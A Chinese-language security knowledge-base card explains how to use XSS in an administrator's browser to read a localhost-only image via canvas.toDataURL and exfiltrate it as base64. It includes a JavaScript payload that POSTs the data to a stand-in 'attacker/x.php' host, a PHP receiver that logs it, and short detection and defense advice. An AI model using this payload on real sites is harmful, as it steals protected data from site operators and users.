---
id: web-generic-xss-canvas-todataurl-localhost-image-base64-exfil
title: XSS 用 canvas.toDataURL 转载入仅本机可访问的同源图片：new Image→drawImage→toDataURL 取 base64 再 POST 外带，urlencoded 传输时 + 变空格需还原
type: scenario
domain: web
path: web/generic/xss
technique: xss-canvas-todataurl-localhost-image-base64-exfil
tags:
- php
- xss
- canvas
- todataurl
- base64
- exfiltration
- localhost
- admin
- web
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1451
  verified_at: '2026-12-21T03:40:17+08:00'
  notes: 已对照原文与图 07/08 核对：getBase64/new Image→canvas.drawImage→toDataURL→POST 到 x.php（v=base64）、x.php 写 log.txt、外网直接访问图片 403 需经 XSS 读图、+ 被转空格需还原（图 08 在线 base64 转图）均与原文一致；原文图片路径入正文时为通用化描述。原文无版本号无 CVE，affected_versions 留空正确；domain=web 等于 path 第一段 web/generic/xss；非 DoS、无『未打通』；卡内无赛事名/题目名/靶场域名/flag 原值。dedup：与 canvas 像素隐写卡、多通道外带卡、存储型 XSS 卡 sink/载体不同，并列保留。
url: /docs/web/generic/xss/web-generic-xss-canvas-todataurl-localhost-image-base64-exfil/
draft: false
kb_aliases:
- canvas.toDataURL XSS 读图
- XSS 读取 127.0.0.1 图片
- 同源图片 base64 外带
- XSS canvas 读 flag 图片
- base64 外带加号变空格
- XSS 读取 403 图片
---

## 一句话结论

当目标图片只允许本机/同源访问（外网直连返回 403），而管理员（本机浏览器）上下文里有 XSS 时，可以在 XSS 脚本里 `new Image()` 载入该图片、`canvas.drawImage` 后调用 `canvas.toDataURL()` 得到 base64 dataURL，再 POST 到攻击者服务器落盘——从而把外网看不到的图片带出来；注意用 `application/x-www-form-urlencoded` 提交时 base64 里的 `+` 会被服务端解码成空格，取回后要先换回 `+` 再 base64 解码。

## 原理

- **同源 canvas 读取**：图片 URL 与 XSS 所在页面同源（如 `http://127.0.0.1/static/img/xxx.jpg`）。在管理员浏览器里 `new Image()` 载入、画到 canvas 后，`canvas.toDataURL()` 不会被「跨域污染」（SecurityError）阻挡，`<img>` 上的 `crossOrigin=''` 在同源场景没有额外影响。
- **为什么外网直连不行**：图片受来源限制，直接访问返回 403（原文：「外网直接访问是不行的，会403，需要通过 xss 来获取图片内容」）；而 XSS 跑在管理员上下文中（管理员以 127.0.0.1 本机访问），请求源就是本机/同源，能读到图。
- **图片路径来源**：管理员页面 HTML 里有 `<img src="/img/iamsecret_555.jpg">`（原文亦称 `./static/img/iamsecret_555.jpg`），从页面源码/响应里读出路径后作为 `getBase64()` 的参数。
- **外带通道**：`toDataURL()` 输出形如 `data:image/jpeg;base64,/9j/4AAQ...` 的长字符串；用 XMLHttpRequest POST 到攻击者 `x.php`（`Content-Type: application/x-www-form-urlencoded`，body `v=<dataURL>`），服务端 `file_put_contents('log.txt', $_POST['v'])` 保存。服务端 `header('Access-Control-Allow-Origin: *')` 只是让响应可读，不影响发送本身。
- **`+` 变空格**：`application/x-www-form-urlencoded` 解码时 `+` 会被当成空格，base64 串里的 `+` 到服务端全部变成空格；还原时把空格换回 `+`，去掉 `data:image/...;base64,` 前缀后再 base64 解码即可恢复图片。也可以在 JS 里先把 `+` 替换成 `%2B`（或整体 `encodeURIComponent`）。
- **配套条件**：XSS 需在能访问该图片的上下文执行（管理员本机浏览器/机器人）；管理员上下文本身又常由 CSRF/存储型 XSS 等拿到（见关联卡）。

## 触发条件

- XSS 在与目标图片同源、且能访问该图片的浏览器上下文执行（如管理员本机浏览器或机器人访问的页面）。
- 图片存在且同源可读（canvas 不被跨域污染，图片响应无 403）。
- 能从页面源码/接口/报错回显中得到图片路径。
- 攻击者服务器能接收外带数据；XSS 未被 CSP 的 connect-src 等拦住。
- 仅限授权测试。

## 利用步骤

1. 从管理员页面源码/回显里找到仅本机可访问的图片路径（如 `/img/secret.jpg` 或 `/static/img/secret.jpg`）。
2. XSS 注入的 JS：`new Image()` 载入该路径 → `onload` 后画到 canvas → `toDataURL()` 取 dataURL → XMLHttpRequest POST 到 `http://attacker/x.php`，body 为 `v=` + dataURL（如有需要把 `+` 先换 `%2B`）。
3. 攻击者 `x.php` 把 `$_POST['v']` 写入 `log.txt`。
4. 取回后把空格还原为 `+`，去掉 `data:image/...;base64,` 前缀再 base64 解码成图片，读出图中内容。

## PoC

```javascript
// 在管理员上下文执行的 XSS 脚本
function getBase64(img){
    function getBase64Image(img) {
        var canvas = document.createElement("canvas");
        canvas.width = img.width;
        canvas.height = img.height;
        var ctx = canvas.getContext("2d");
        ctx.drawImage(img, 0, 0, canvas.width, canvas.height);
        return canvas.toDataURL();
    }
    var image = new Image();
    image.crossOrigin = '';
    image.src = img;
    return new Promise((resolve) => {
        image.onload = function () { resolve(getBase64Image(image)); };
    });
}
getBase64('http://127.0.0.1/static/img/secret.jpg').then(base64 => {
    var x = new XMLHttpRequest();
    x.open('POST', 'http://attacker/x.php', true);
    x.setRequestHeader('Content-type', 'application/x-www-form-urlencoded');
    x.send('v=' + base64);
});
```

```php
<?php
header('Access-Control-Allow-Origin: *');
file_put_contents('log.txt', $_POST['v']);
```

```text
# 还原：把 log.txt 中的空格换回 '+'，去掉 data:image/...;base64, 前缀，再 base64 解码
```

## 变体与关联

- 关联：[[web-generic-xss-xhr-localhost-ip-allowlist-bypass-rce]]（同机管理员浏览器上下文访问 localhost 端点）、[[web-generic-xss-data-exfiltration-jsonp-image-beacon-multi-channel]]（外带通道选择）、[[web-generic-xss-sql-console-hex-literal-result-csrf-localhost-admin]]（同一链路里取得管理员上下文的前置 XSS）。
- 变体：图片换成 `fetch(url).then(r=>r.text())` 可读文本类资源；外带可改 `navigator.sendBeacon`、`<img src>`（GET，注意 URL 长度）或 `FormData`；编码前把 base64 的 `+`/`/`/`=` 做 URL 安全处理。
- 边界：图片跨域时 canvas 被污染、`toDataURL` 抛 SecurityError；图片需要登录/一次性 token；CSP `connect-src`/`img-src` 白名单限制；XSS 不在能访问图片的上下文（如攻击者自己的浏览器）时需改走服务端 SSRF 等路径。

## 检测与防御

- 防御：敏感图片/文件不要只靠来源 IP 限制，应走鉴权并避免可被 XSS 同源读取；图片加 `Content-Disposition`/独立域名；对输出页面做严格编码防 XSS；加 CSP 限制外连。
- 检测：管理员浏览器出现 `canvas.toDataURL` 触发的异常对外 POST（含 `v=data:image` 大字段）；外部 `x.php` 之类一次性接收端点；XSS 注入点与管理员页面的异常脚本。
